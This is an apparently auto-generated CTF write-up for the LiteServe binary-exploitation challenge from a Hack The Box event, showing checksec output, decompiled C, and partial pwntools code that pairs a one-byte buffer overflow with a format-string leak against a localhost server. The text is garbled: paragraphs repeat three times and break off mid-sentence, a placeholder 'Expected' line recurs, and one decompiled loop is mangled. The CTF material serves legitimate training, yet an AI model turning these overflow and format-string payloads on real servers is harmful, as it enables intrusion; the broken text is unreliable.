# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4EF5C7B31CD0AB77`
> Repository: hackthebox/business-ctf-2025
> Original path: pwn/LiteServe/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/LiteServe/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

LiteServe ​ 30th April 2025 ​ Prepared By: 131LL ​ Challenge Author(s): 131LL ​ Difficulty: Easy ​ Classification: Official

## Concept

LiteServe ​ 30th April 2025 ​ Prepared By: 131LL ​ Challenge Author(s): 131LL ​ Difficulty: Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic debugging skills
- Familiarity with buffer overflows
- Basic format string vulnerability exploitation

## Tools

curl, python, pwntools, checksec, file, ghidra

## Phases

### analysis: Protections

Let's start by running checksec against the binary we are given: The only thing that stands out is that PIE is not enabled.

```bash
checksec --file=server
  Arch:     amd64-64-little
  RELRO:    Partial RELRO
  Stack:    Canary found
  NX:       NX enabled
  PIE:      No PIE (0x400000)
```

### analysis: Disassembly ⛏️

Let's take a closer look using Ghidra. There is plenty of code here, so we will focus on the interesting parts. A new thread opens to handle each client that connects. A ctx struct is used for each request to keep track of data sent to the server, and data the server will be sending back. There is also a ctx->debug field that is used throughout the code, printing info messages when set to true. In the main() function, a global variable PRIV_MODE is initialized to "OFF": It is later used in the e

```c
void init_ctx(ctx_t *ctx,_Bool debug_mode)
{
  _Bool debug_mode_local;
  ctx_t *ctx_local;
  
  if (debug_mode) {
    puts("init_ctx()");
  }
  memset(ctx,0,1000000);
  memset(ctx->method,0,0x10);
  memset(ctx->route,0,0x80);
  memset(ctx->http_version,0,0x10);
  memset(ctx->filepath,0,0x80);
  memset(ctx->file_extension,0,0x24);
  memset(ctx->host_header,0,0x80);
  memset(ctx->user_agent_header,0,0x80);
  memset(ctx->accept_header,0,0x80);
  memset(ctx->accept_language_header,0,0x80);
  memset(ctx->accept_encoding_header,0,0x80);
  memset(ctx->connection_header,0,0x80);
  memset(ctx->status,0,0x10);
  memset(ctx->response,0,1000000);
  memset(ctx->mime_type,0,0x20);
  ctx->debug = debug_mode;
  return;
}
```

**Expected:** return files that have a ".

### analysis: Disassembly ⛏️ (command 2)

Let's take a closer look using Ghidra. There is plenty of code here, so we will focus on the interesting parts. A new thread opens to handle each client that connects. A ctx struct is used for each request to keep track of data sent to the server, and data the server will be sending back. There is also a ctx->debug field that is used throughout the code, printing info messages when set to true. In the main() function, a global variable PRIV_MODE is initialized to "OFF": It is later used in the e

```c
priv_mode = getenv("PRIV_MODE");
if (priv_mode == (char *)0x0) {
  PRIV_MODE[0] = 'O';
  PRIV_MODE[1] = 'F';
  PRIV_MODE[2] = 'F';
  PRIV_MODE[3] = '\0';
}
else {
  iVar2 = strcmp(priv_mode,"ON");
  if (iVar2 == 0) {
    PRIV_MODE[0] = 'O';
    PRIV_MODE[1] = 'N';
    PRIV_MODE[2] = '\0';
  }
  else {
    PRIV_MODE[0] = 'O';
    PRIV_MODE[1] = 'F';
    PRIV_MODE[2] = 'F';
    PRIV_MODE[3] = '\0';
  }
}
```

**Expected:** return files that have a ".

### analysis: Disassembly ⛏️ (command 3)

Let's take a closer look using Ghidra. There is plenty of code here, so we will focus on the interesting parts. A new thread opens to handle each client that connects. A ctx struct is used for each request to keep track of data sent to the server, and data the server will be sending back. There is also a ctx->debug field that is used throughout the code, printing info messages when set to true. In the main() function, a global variable PRIV_MODE is initialized to "OFF": It is later used in the e

```c
_Bool extension_is_allowed(ctx_t *ctx)

{
  long lVar1;
  _Bool _Var2;
  int iVar3;
  size_t __n;
  long in_FS_OFFSET;
  ctx_t *ctx_local;
  size_t n;
  size_t i;
  char *allowed_extensions [7];
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (ctx->debug != false) {
    puts("extension_is_allowed()");
  }
  n = 2;
  allowed_extensions[0] = "html";
  allowed_extensions[1] = "htm";
  allowed_extensions[2] = "txt";
  allowed_extensions[3] = "jpg";
  allowed_extensions[4] = "jpeg";
  allowed_extensions[5] = "png";
  allowed_extensions[6] = "pdf";
  iVar3 = strcmp(PRIV_MODE,"ON");
  if (iVar3 == 0) {
    n = 7;
  }
  i = 0;
  do {
    if (n file_extension,allowed_extensions[i],__n);
    if (iVar3 == 0) {
      _Var2 = true;
      goto LAB_00402378;
    }
    i = i + 1;
  } while( true );
}
```

**Expected:** return files that have a ".

### exploitation: Exploitation

So, to recap, we will be exploiting a buffer overflow and a format string vulnerability. They both need to happen on the same request, since a new ctx struct is used for every request, and thus the overwrite on ctx->debug through the buffer overflow would be useless on the next request we send. Let's start with a basic template for our challenge: The first part is very easy, we will simply write one byte past the size of the mime type buffer (32 bytes), overwriting the ctx->debug field with a no

```python
#!/usr/bin/env python3
import socket
from pwn import *

_bin = "../challenge/server"
elf = ELF(_bin, checksec=False)
context.binary = elf

ip = "localhost"
port = 1337

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((ip, port))
```

### exploitation: Exploitation (command 2)

So, to recap, we will be exploiting a buffer overflow and a format string vulnerability. They both need to happen on the same request, since a new ctx struct is used for every request, and thus the overwrite on ctx->debug through the buffer overflow would be useless on the next request we send. Let's start with a basic template for our challenge: The first part is very easy, we will simply write one byte past the size of the mime type buffer (32 bytes), overwriting the ctx->debug field with a no

```python
# overflow ctx->debug
route = b"xxxx.html"
route += b"A" * (33 - 4) # "html" len = 4
```

### exploitation: Exploitation (command 3)

So, to recap, we will be exploiting a buffer overflow and a format string vulnerability. They both need to happen on the same request, since a new ctx struct is used for every request, and thus the overwrite on ctx->debug through the buffer overflow would be useless on the next request we send. Let's start with a basic template for our challenge: The first part is very easy, we will simply write one byte past the size of the mime type buffer (32 bytes), overwriting the ctx->debug field with a no

```python
def send_req_pload(route, headers={}):
  request = b"GET " + route + b" HTTP/1.1\r\n"
  for key, value in headers.items():
    if isinstance(key, str): key = key.encode()
    if isinstance(value, str): value = value.encode()
    request += key + b": " + value + b"\r\n"
  request += b"\r\n"
  sock.sendall(request)

header_pload = b"curl" # "/" missaligns the payload - skip it since its not being checked

# use this to find the offset ( = 8 )
header_pload += b"AAAAAAAA%8$p"

headers = {"Connection": "close", "User-Agent": header_pload}

send_req_pload(route, headers=headers)

# Close the socket
sock.close()
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `pwn/LiteServe/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/LiteServe/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
